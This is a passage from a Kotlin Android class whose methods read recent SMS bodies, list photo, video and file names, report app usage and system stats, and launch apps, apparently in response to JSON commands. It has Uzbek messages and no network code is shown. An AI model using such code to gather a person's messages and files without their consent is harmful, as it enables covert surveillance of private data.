            arrayOf(Telephony.Sms.ADDRESS, Telephony.Sms.BODY), null, null,
            "${Telephony.Sms.DATE} DESC"
        ) ?: return "Ruxsat yo'q"
        val sb = StringBuilder("SMSlar:\n")
        cur.use { c ->
            var i = 0
            while (c.moveToNext() && i < 30) {
                sb.append("• ${c.getString(1) ?: ""}\n\n")
                i++
            }
        }
        return sb.toString()
    }

    private fun photos(): String {
        val cur = ctx.contentResolver.query(
            MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
            arrayOf(MediaStore.Images.Media.DISPLAY_NAME), null, null,
            "${MediaStore.Images.Media.DATE_ADDED} DESC"
        ) ?: return "Ruxsat yo'q"
        val sb = StringBuilder("Rasmlar:\n")
        cur.use { c ->
            var i = 0
            while (c.moveToNext() && i < 20) {
                sb.append("• ${c.getString(0)}\n")
                i++
            }
        }
        return sb.toString()
    }

    private fun videos(): String {
        val cur = ctx.contentResolver.query(
            MediaStore.Video.Media.EXTERNAL_CONTENT_URI,
            arrayOf(MediaStore.Video.Media.DISPLAY_NAME), null, null,
            "${MediaStore.Video.Media.DATE_ADDED} DESC"
        ) ?: return "Ruxsat yo'q"
        val sb = StringBuilder("Videolar:\n")
        cur.use { c ->
            var i = 0
            while (c.moveToNext() && i < 20) {
                sb.append("• ${c.getString(0)}\n")
                i++
            }
        }
        return sb.toString()
    }

    private fun appinfo(args: JSONObject?): String {
        val pkg = args?.optString("raw")?.trim()
        if (pkg.isNullOrEmpty()) return "Paket kerak"
        return try {
            val info = ctx.packageManager.getApplicationInfo(pkg, 0)
            "Nomi: ${ctx.packageManager.getApplicationLabel(info)}\nPaket: $pkg"
        } catch (_: Exception) { "Topilmadi: $pkg" }
    }

    private fun launch(args: JSONObject?): String {
        val pkg = args?.optString("raw")?.trim()
        if (pkg.isNullOrEmpty()) return "Paket kerak"
        val intent = ctx.packageManager.getLaunchIntentForPackage(pkg) ?: return "Ochib bo'lmadi"
        intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
        return try {
            ctx.startActivity(intent)
            "Ochildi: $pkg"
        } catch (e: Exception) { "XATO: ${e.message}" }
    }

    private fun activityInfo(): String {
        val am = ctx.getSystemService(Context.ACTIVITY_SERVICE) as ActivityManager
        val m = ActivityManager.MemoryInfo()
        am.getMemoryInfo(m)
        val cpu = cpuUsage()
        val up = SystemClock.elapsedRealtime() / 1000
        return "RAM: ${gb(m.totalMem - m.availMem)} / ${gb(m.totalMem)} (bo'sh ${gb(m.availMem)})\n" +
                "CPU: ${if (cpu >= 0) "$cpu%" else "o'lchanmadi"}\n" +
                "Uptime: ${up / 3600}s ${(up % 3600) / 60} daqiqa"
    }

    private fun cpuUsage(): Int {
        fun read(): LongArray? = try {
            val line = File("/proc/stat").readLines().firstOrNull { it.startsWith("cpu ") } ?: return null
            val nums = line.trim().split(Regex("\\s+")).drop(1).mapNotNull { it.toLongOrNull() }
            if (nums.size < 4) null else LongArray(nums.size) { nums[it] }
        } catch (_: Exception) { null }
        val a = read() ?: return -1
        try { Thread.sleep(250) } catch (_: Exception) {}
        val b = read() ?: return -1
        val idleA = a[3] + a.getOrElse(4) { 0L }
        val idleB = b[3] + b.getOrElse(4) { 0L }
        val dt = b.sum() - a.sum()
        val di = idleB - idleA
        if (dt <= 0) return -1
        return ((dt - di) * 100 / dt).toInt()
    }

    private fun usage(): String {
        val u = ctx.getSystemService(Context.USAGE_STATS_SERVICE) as android.app.usage.UsageStatsManager
        val end = System.currentTimeMillis()
        val stats = u.queryUsageStats(
            android.app.usage.UsageStatsManager.INTERVAL_DAILY,
            end - 86400000L, end
        )
        if (stats.isNullOrEmpty()) return "Usage ruxsat yo'q"
        val sb = StringBuilder("Foydalanish:\n")
        stats.sortedByDescending { it.totalTimeInForeground }.take(10).forEach { st ->
            val min = st.totalTimeInForeground / 60000
            if (min > 0) sb.append("• ${st.packageName}: $min daqiqa\n")
        }
        return sb.toString()
    }

    private fun files(args: JSONObject?): String {
        val raw = args?.optString("raw")?.trim()
        val dir = if (raw.isNullOrEmpty()) Environment.getExternalStorageDirectory().absolutePath else raw
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R && !Environment.isExternalStorageManager()) {
            return "Barcha fayllar ruxsati yo'q."
        }
        val f = File(dir)
        if (!f.exists() || !f.isDirectory) return "Katalog topilmadi"
        val files = f.listFiles() ?: return "Bo'sh"
        val sb = StringBuilder("$dir:\n")
        var count = 0
        for (file in files) {
            if (count >= 50) break
            sb.append(if (file.isDirectory) "D " else "F ").append(file.name).append("\n")
            count++
        }
        return sb.toString()
    }

    private fun bat(): Int {
        val bm = ctx.getSystemService(Context.BATTERY_SERVICE) as BatteryManager
        return bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
    }
}
